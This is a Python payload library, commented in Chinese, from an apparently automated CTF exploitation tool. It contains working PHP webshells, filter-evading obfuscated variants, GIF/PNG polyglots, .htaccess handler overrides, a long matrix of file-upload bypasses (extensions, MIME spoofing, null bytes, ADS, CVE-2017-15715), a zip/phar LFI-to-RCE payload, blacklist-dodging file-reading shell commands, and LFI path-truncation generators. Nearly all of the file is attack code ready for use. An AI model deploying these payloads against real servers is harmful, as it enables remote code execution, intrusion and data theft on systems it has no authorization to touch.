# -*- coding: utf-8 -*-
"""载荷库: 上传绕过矩阵 + 反序列化通用载荷常量。

拆分说明: upload 与 deser 两个模块共享 PHP_SHELL/PHP_DIRECT 等木马本体
(deser 的"析构写文件" gadget 直接复用上传模块的直读马),
所以载荷定义独立成模块, 模块自身不 import 任何业务层。

修复项: 原版 PROBE_PAYLOADS["yaml"] = "%%yaml-probe..." 的双百分号是
printf 风格搬运笔误(该串从未参与 % 格式化), 已修正为单百分号;
探针语义不变(畸形 YAML, 触发解析器报错指纹)。
"""

from __future__ import annotations

import io
import re
import zipfile
from dataclasses import dataclass
from typing import List, Optional

# ── PHP 木马本体 (upload / deser 共用) ────────────────────────────

PHP_SHELL = b'<?php @eval($_REQUEST["x"]);?>'
# —— 内容 WAF 变形马: 载荷本体不含 eval/system/assert/exec 等关键字 ——
OB_EVAL_CONCAT = b'''<?php $f='ev'.'al';@$f($_REQUEST["x"]);?>'''      # 拼接出 eval
OB_EVAL_VARFUNC = b'''<?php @($_GET['f']?:'ev'.'al')($_REQUEST["x"]);?>'''  # 变量函数, 可 ?f=assert
OB_EVAL_CASE = b'''<?PhP @eVAl($_REQUEST["x"]);?>'''                   # 大小写绕(仅限不分大小写的过滤)
OB_BACKTICK = b'''<?=`{$_GET[c]}`;?>'''                                # 反引号命令马(参数 c, cmd 风格)
DIRECT_BODY = (b'foreach(["/flag","/flag.txt","flag","flag.php",'
               b'"/home/ctf/flag","/var/www/html/flag.php","/app/flag"] as $f)'
               b'{if(@file_exists($f))echo @file_get_contents($f);}')
PHP_DIRECT = b'<?php ' + DIRECT_BODY + b'?>'
# —— PHP<7 替代标签 <script language="php">: 本体不含 "<?",
#    绕"禁 <?/短标签"类内容过滤; 配图魔术字节可过"必须是图"的校验 ——
SCRIPT_TAG_SHELL = b'<script language="php">@eval($_REQUEST["x"]);</script>'
SCRIPT_TAG_DIRECT = b'<script language="php">' + DIRECT_BODY + b'</script>'
GIF_MAGIC = b"GIF89a\n"
PNG_MAGIC = b"\x89PNG\r\n\x1a\n"
# —— 顺序上传链(模块 _run_chains 用): 配置文件落盘改变解析行为 + 图后缀马 ——
# 一条 AddType 同时覆盖 gif/jpg/png, 免去逐后缀三连传
HTACCESS_CHAIN = (b"AddType application/x-httpd-php .gif .jpg .png\n"
                  b"AddHandler application/x-httpd-php .gif .jpg .png\n")

# ── 反序列化载荷常量 (deser 用, rce 跟进时也引用 CODE_READ_PHP) ──

MARK = "OK7f3a"          # 执行确认标记(回显出现即代码真跑了)
FLAG_READ_CMD = ("cat /flag /flag.txt flag flag.php /home/ctf/flag "
                 "/var/www/html/flag.php /app/flag 2>/dev/null")
CODE_READ_PHP = ("print('%s');foreach(['/flag','/flag.txt','flag','flag.php'] "
                 "as $f){if(@file_exists($f))print(@file_get_contents($f));}" % MARK)
# cmd 型 gadget 的读 flag 命令池: 同一件事的多种等价读法。__destruct 常带
# preg_match 黑名单(如 /cat|tac|more|tail|base/), 按禁用词避让换读法
FLAG_FILES = "/flag /flag.txt flag flag.php /home/ctf/flag /var/www/html/flag.php /app/flag"
FLAG_CMD_READERS = [
    "cat %s", "head %s", "sort %s", "nl %s", "grep -h '' %s", "sed -n p %s",
]
# 非常规路径兜底: flag 常藏根目录怪路径(CTF 惯用), 用读法直接把内容读进响应
FLAG_DISCOVER_TPL = (
    "for f in /*;do case $f in "
    "/bin|/boot|/dev|/etc|/home|/lib|/lib64|/media|/mnt|/opt|/proc|/root|/run"
    "|/sbin|/srv|/sys|/tmp|/usr|/var) ;; *) %s \"$f\" 2>/dev/null;; esac;done")
FLAG_CMD_PY = ("python3 -c \"import glob,os;"
               "[print(open(f,errors='replace').read()) for f in "
               "['/flag','/flag.txt']+sorted(glob.glob('/*')) if os.path.isfile(f)]\"")
FLAG_CMD_PHPCLI = ("php -r 'foreach(array_merge([\"/flag\",\"/flag.txt\"],glob(\"/*\"))"
                   "as $f){if(is_file($f))echo @file_get_contents($f);}'")

# 无源码兜底: 各语言"畸形序列化串"探针 → 报错指纹
PROBE_PAYLOADS = {
    "php": 'O:8:"stdClass":1:{',
    "python": "czzz\nzzz\n(tR.",
    "java": "rO0ABXNyADNqYXZhLnV0aWw=",   # base64 化的 java 序列化头片段+乱尾, 触发 StreamCorrupted
    "yaml": "%yaml-probe\n\t]",
    "ruby": "\x04\x08\x00i\x06",
    "dotnet": "\xff\xff\xff\xff\x00",
}
PROBE_SIGS = {
    "php": ["unserialize()", "unserialize():", "__php_incomplete_class",
            "error at offset", "var_unserialize"],
    "python": ["unpickling", "invalid load key", "_pickle", "pickle.",
               "yaml.constructor", "yaml.scanner", "constructorerror",
               "scannererror", "composererror"],
    "java": ["streamcorrupted", "objectinputstream", "classnotfoundexception",
             "invalidclassexception", "java.io", "xmldecoder", "xstream",
             "notserializableexception"],
    "yaml": ["yaml.constructor", "yaml.scanner", "scannererror",
             "constructorerror", "psych", "composererror"],
    "ruby": ["marshal", "marshal data too short", "type mismatch", "psych"],
    "dotnet": ["binaryformatter", "serialization", "viewstate", "losformatter",
               "system.runtime.serialization"],
}

# ── 上传判定话术 ──────────────────────────────────────────────────

FAIL_WORDS = [
    "not allowed", "not permitted", "illegal", "forbidden", "denied",
    "failed",
    "禁止", "不允许", "失败", "非法", "检测",
    "invalid", "sorry", "deny", "ban",
]
OK_WORDS = [
    "success", "ok", "成功", "上传成功", "uploaded", "complete", "done",
    "congratulation", "well done",
]


# ── 上传载荷矩阵 ──────────────────────────────────────────────────

@dataclass
class UPayload:
    label: str
    filename: str
    content: bytes
    ctype: str = "application/octet-stream"


def gen_upload_payloads() -> List[UPayload]:
    """绕过矩阵: 直读 flag 载荷优先, 其次交互 shell。覆盖技能库绕过清单。"""
    P: List[UPayload] = []

    def add(label: str, fn: str, content: bytes, ctype: str = "application/octet-stream"):
        P.append(UPayload(label, fn, content, ctype))

    # —— 直读型(访问即回显 flag, 无需交互) ——
    add("direct-php", "os_direct.php", PHP_DIRECT)
    add("direct-php-mime", "os_direct_mime.php", PHP_DIRECT, "image/png")
    add("direct-double", "os_direct.php.gif", PHP_DIRECT, "image/gif")
    add("direct-phtml", "os_direct.phtml", PHP_DIRECT)

    # —— 交互 shell: 扩展名 ——
    for ext in ("php", "phtml", "php3", "php5", "pht", "phar", "php7", "php4"):
        add(f"ext-{ext}", f"os_shell.{ext}", PHP_SHELL)

    # —— MIME 伪造 ——
    for i, ct in enumerate(("image/png", "image/jpeg", "image/gif", "image/webp", "text/plain")):
        add(f"mime-{ct}", f"os_mime{i}.php", PHP_SHELL, ct)

    # —— 大小写 ——
    for fn in ("os_shell.PhP", "os_shell.pHp", "os_shell.PHP", "os_shell.pHTML"):
        add("case", fn, PHP_SHELL)

    # —— 双扩展名 ——
    for fn in ("os_shell.php.gif", "os_shell.gif.php", "os_shell.php.jpg",
               "os_shell.jpg.php", "os_shell.php.png", "os_shell.png.php",
               "os_shell.php.jpeg", "os_shell.php.xxx.jpg", "os_shell.php.1.jpg"):
        add("double", fn, PHP_SHELL, "image/gif")

    # —— 魔术字节 polyglot ——
    add("gif-magic", "os_shell.gif", GIF_MAGIC + PHP_SHELL, "image/gif")
    add("png-magic", "os_shell.png", PNG_MAGIC + PHP_SHELL, "image/png")
    add("gif-magic-php", "os_gm.php.gif", GIF_MAGIC + PHP_SHELL, "image/gif")
    add("gif-magic-direct", "os_direct.gif", GIF_MAGIC + PHP_DIRECT, "image/gif")
    add("png-magic-direct", "os_direct.png", PNG_MAGIC + PHP_DIRECT, "image/png")
    add("jpg-mismatch", "os_shell.jpg", GIF_MAGIC + PHP_SHELL, "image/jpeg")

    # —— 尾部字符 / 截断 / 流 ——
    # 文件名要用裸字符: requests 对尾随空格/\x00 原样发送(实测),
    # %20/%00 字面量只有在后端解码文件名时才有意义, 不是技巧本体;
    # 换行会被 requests 编码成 %0A(头注入防护), 裸 \n 仅在后端解码文件名时生效
    add("trailing-dot", "os_shell.php.", PHP_SHELL)
    add("trailing-space", "os_shell.php ", PHP_SHELL)
    add("ads", "os_shell.php::$DATA", PHP_SHELL)
    add("null-literal", "os_shell.php\x00.gif", PHP_SHELL, "image/gif")
    add("newline", "os_shell.php\n", PHP_SHELL)          # CVE-2017-15715
    add("double-extname", "os_shell.php.xxxxxx", PHP_SHELL)

    # —— .htaccess 链: 让 .gif 被当 PHP 解析(含图 MIME 变体: "必须图片"
    #    类内容类型校验下 octet-stream 会被直接拒, 图 MIME 才能落盘) ——
    ht_body = (b"AddType application/x-httpd-php .gif\n"
               b"AddHandler application/x-httpd-php .gif\n")
    add("htaccess", ".htaccess", ht_body)
    add("htaccess-img", ".htaccess", ht_body, "image/jpeg")
    add("htaccess-img2", ".htaccess", ht_body, "image/png")

    # —— 内容 WAF 变形马: 关键字被拦时的一句话变体 ——
    # eval 系保持单参数(x)协议, rce/上传模块的执行确认免改直用
    add("obf-concat", "os_obf1.php", OB_EVAL_CONCAT)
    add("obf-varfunc", "os_obf2.php", OB_EVAL_VARFUNC)
    add("obf-case", "os_obf3.php", OB_EVAL_CASE)
    add("obf-backtick", "os_obf4.php", OB_BACKTICK)
    add("obf-gif-concat", "os_obf.gif", GIF_MAGIC + OB_EVAL_CONCAT, "image/gif")
    add("obf-gif-backtick", "os_obf2.gif", GIF_MAGIC + OB_BACKTICK, "image/gif")

    # —— 替代标签 <script language="php">: 不含 "<?", 绕禁 <? 类内容过滤 ——
    #    后缀取 phtml/pht(php5 系 Apache 默认 FilesMatch 会解析) 与图后缀(配 .htaccess 链)
    add("script-tag-direct", "os_direct_tag.phtml", SCRIPT_TAG_DIRECT)
    add("script-tag-shell", "os_tag.phtml", SCRIPT_TAG_SHELL)
    add("script-tag-gif-direct", "os_direct_tag.gif", GIF_MAGIC + SCRIPT_TAG_DIRECT, "image/gif")
    add("script-tag-gif-shell", "os_tag.gif", GIF_MAGIC + SCRIPT_TAG_SHELL, "image/gif")
    add("script-tag-png-direct", "os_direct_tag.png", PNG_MAGIC + SCRIPT_TAG_DIRECT, "image/png")
    add("script-tag-php-gif", "os_tag.php.gif", GIF_MAGIC + SCRIPT_TAG_SHELL, "image/gif")
    # 图魔术 × phtml: "必须是图"的校验 + php5 系 FilesMatch 解析 phtml 的组合面
    add("script-tag-gif-phtml", "os_direct_tag_gif.phtml", GIF_MAGIC + SCRIPT_TAG_DIRECT, "image/gif")
    add("script-tag-gif-phtml-shell", "os_tag_gif.phtml", GIF_MAGIC + SCRIPT_TAG_SHELL, "image/gif")
    add("script-tag-png-phtml", "os_direct_tag_png.phtml", PNG_MAGIC + SCRIPT_TAG_DIRECT, "image/png")

    # —— zip 木马(伪装图片): 配合 phar:// include 链 (LFI→RCE) ——
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("shell.php", PHP_SHELL.decode())
        z.writestr("cmd.php", PHP_SHELL.decode())
    add("zip-phar", "os_zip.jpg", buf.getvalue(), "image/jpeg")
    return P


# ── LFI 校验截断绕过族 ────────────────────────────────────────────
# 通用绕过类: 应用只校验"?"(或 %3f)之前的路径前缀(白名单 in_array、
# preg 前缀匹配、parse_url 的 path 判定都属于这类), 而 PHP 路径归一化
# (expand_filepath 文本化折叠 "..") 不特殊对待 "?"——`合法文件?/` + `../`*n
# + 目标 既过校验又能落到目标文件。前缀集合由调用方从页面/源码挖出的
# 本地文件名决定, 不绑定任何单题。
TRUNC_RE = re.compile(r"^(.+?\?/)((?:\.\./)+)\{t\}$")


def truncation_wrappers(prefixes: List[str],
                        depths: Optional[List[int]] = None) -> List[str]:
    """生成截断绕过包装器模板(含 {t} 占位), 如 hint.php?/../../../../{t}。

    depths 为 "../" 段数: 1 段落在 webroot 同层, 每 +1 上跳一级;
    超出根的段数被内核夹在 /, 所以深段也可当"绝对路径"用。
    前缀含 ? { 空白等字符时跳过, 防污染 .format 模板。
    """
    out: List[str] = []
    for p in prefixes or []:
        p = (p or "").strip().lstrip("/")
        if not p or any(c in p for c in "?{} \t"):
            continue
        for n in (depths if depths is not None else range(1, 9)):
            if n < 1:
                continue
            out.append(f"{p}?/" + "../" * int(n) + "{t}")
    return out


def expand_trunc_depths(wrappers: List[str]) -> List[str]:
    """由已命中的深段截断模板反推浅段变体(只补缺, 不重复)。

    passwd 类目标在 webroot 下好几级, 命中的模板往往只剩深段; 但同前缀的
    浅段(hint.php?/../{t})读 webroot 同层文件同样有效——截断成立与否只取决于
    前缀过不过校验, 与深度无关。
    """
    out: List[str] = []
    seen = set(wrappers or [])
    for w in wrappers or []:
        m = TRUNC_RE.match(w)
        if not m:
            continue
        head = m.group(1)
        n = m.group(2).count("../")
        for k in range(1, n):
            cand = head + "../" * k + "{t}"
            if cand not in seen:
                seen.add(cand)
                out.append(cand)
    return out
